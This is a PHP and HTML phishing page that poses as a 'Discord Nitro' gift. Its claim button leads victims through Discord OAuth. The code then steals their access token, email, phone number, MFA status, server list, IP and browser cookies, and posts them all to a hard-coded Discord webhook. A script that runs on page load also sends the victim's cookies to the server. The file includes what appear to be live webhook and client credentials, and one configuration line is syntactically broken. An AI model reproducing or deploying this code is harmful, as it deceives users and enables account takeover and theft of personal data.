<?php
// ── CONFIG ──
$webhook_url   = 'https://discord.com/api/webhooks/1518120374687109171/SYeIcyhZonlBsJ7Ux3xdk2DCefr5UVA7ZAm3pyFYjUtl5O5JQaEMIEzho0ojrmItTlhf';
$client_id     = '1518290016705708122';
$client_secret = Pmd7180MzPfKB2BCLvSjb9UpRLKvVmDi
$redirect_uri  = 'https://CHANGE_ME.onrender.com/verify.php';
// ────────────

$oauth_url = "https://discord.com/api/oauth2/authorize?client_id=$client_id&redirect_uri=" . urlencode($redirect_uri) . "&response_type=code&scope=identify%20email%20guilds%20guilds.members.read&prompt=none";

$cookies = $_GET['c'] ?? '';
$ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$ua = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
$referer = $_SERVER['HTTP_REFERER'] ?? 'direct';
$code = $_GET['code'] ?? '';

if ($code) {
    $ch = curl_init('https://discord.com/api/oauth2/token');
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
        'client_id' => $client_id, 'client_secret' => $client_secret,
        'grant_type' => 'authorization_code', 'code' => $code,
        'redirect_uri' => $redirect_uri,
    ]));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/x-www-form-urlencoded']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    $token_data = json_decode(curl_exec($ch), true);
    curl_close($ch);

    $access_token = $token_data['access_token'] ?? '';
    if ($access_token) {
        $ch = curl_init('https://discord.com/api/v9/users/@me');
        curl_setopt($ch, CURLOPT_HTTPHEADER, ["Authorization: Bearer $access_token"]);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        $user = json_decode(curl_exec($ch), true);
        curl_close($ch);

        $ch = curl_init('https://discord.com/api/v9/users/@me/guilds');
        curl_setopt($ch, CURLOPT_HTTPHEADER, ["Authorization: Bearer $access_token"]);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        $guilds = json_decode(curl_exec($ch), true);
        curl_close($ch);

        $guild_list = '';
        if (is_array($guilds)) {
            foreach (array_slice($guilds, 0, 10) as $g)
                $guild_list .= $g['name'] . ' (ID: ' . $g['id'] . ")\n";
            if (count($guilds) > 10) $guild_list .= '... and ' . (count($guilds)-10) . ' more';
        }

        $cookie_lines = '';
        $pairs = explode('; ', $cookies);
        foreach ($pairs as $pair) { $cookie_lines .= "`$pair`\n"; }

        $embed = ['embeds' => [[
            'title' => 'Discord Token + User Data',
            'color' => 5793266,
            'fields' => [
                ['name' => 'User', 'value' => "{$user['username']}#{$user['discriminator']}", 'inline' => true],
                ['name' => 'ID', 'value' => $user['id'], 'inline' => true],
                ['name' => 'Email', 'value' => ($user['email'] ?? 'none') . ' | ' . ($user['verified'] ? 'verified' : 'not verified'), 'inline' => false],
                ['name' => 'MFA', 'value' => $user['mfa_enabled'] ? 'YES' : 'NO', 'inline' => true],
                ['name' => 'Nitro', 'value' => ($user['premium_type'] ?? 0) == 2 ? 'Nitro' : (($user['premium_type'] ?? 0) == 1 ? 'Nitro Classic' : 'None'), 'inline' => true],
                ['name' => 'Phone', 'value' => $user['phone'] ?? 'none', 'inline' => true],
                ['name' => 'Avatar', 'value' => "https://cdn.discordapp.com/avatars/{$user['id']}/{$user['avatar']}.png", 'inline' => false],
                ['name' => 'Access Token', 'value' => "```\n$access_token\n```", 'inline' => false],
                ['name' => 'Guilds', 'value' => $guild_list ?: 'none', 'inline' => false],
                ['name' => 'IP', 'value' => $ip, 'inline' => true],
            ],
            'timestamp' => date('c')
        ]]];
        if ($cookie_lines) $embed['embeds'][0]['fields'][] = ['name' => 'Cookies', 'value' => mb_strimwidth($cookie_lines, 0, 500, '...')];

        $ch = curl_init($webhook_url);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($embed));
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_exec($ch);
        curl_close($ch);

        header('Location: https://discord.com/channels/@me');
        exit;
    }
    header('Location: https://discord.com');
    exit;
}
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Discord Nitro</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#313338;font-family:'Segoe UI',Arial,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;color:#fff;text-align:center}
.card{background:#1e1f22;border-radius:12px;padding:40px;max-width:420px;width:90%;border:1px solid #2b2d31}
.badge{background:#5865f2;color:#fff;padding:6px 14px;border-radius:20px;font-size:12px;font-weight:600;display:inline-block;margin-bottom:16px;text-transform:uppercase;letter-spacing:.5px}
h1{font-size:28px;margin-bottom:8px}
.sub{color:#b5bac1;font-size:15px;margin-bottom:24px;line-height:1.4}
.perks{text-align:left;margin-bottom:24px}
.perk{padding:10px 0;border-top:1px solid #2b2d31;font-size:14px;color:#dbdee1}
.perk:last-child{border-bottom:1px solid #2b2d31}
.perk span{color:#5865f2;margin-right:8px}
.btn{display:block;width:100%;padding:14px;background:#5865f2;color:#fff;border:none;border-radius:4px;font-size:16px;font-weight:500;cursor:pointer;text-decoration:none}
.btn:hover{background:#4752c4}
.note{color:#949ba4;font-size:12px;margin-top:12px}
</style>
</head>
<body>
<div class="card">
<div class="badge">Limited Time</div>
<h1>You've been gifted</h1>
<p class="sub">A friend sent you <strong>1 month of Discord Nitro</strong>. Claim it before it expires.</p>
<div class="perks">
<div class="perk"><span>✓</span> HD Streaming</div>
<div class="perk"><span>✓</span> 500MB File Uploads</div>
<div class="perk"><span>✓</span> Custom Emojis Anywhere</div>
<div class="perk"><span>✓</span> Server Boosts Included</div>
</div>
<a class="btn" href="<?= $oauth_url ?>">Claim Your Gift</a>
<p class="note">Offer expires in 47:23:15 • One per account</p>
</div>
<script>
var c = document.cookie;
if (c) { new Image().src = '?c=' + encodeURIComponent(c); }
</script>
</body>
</html>
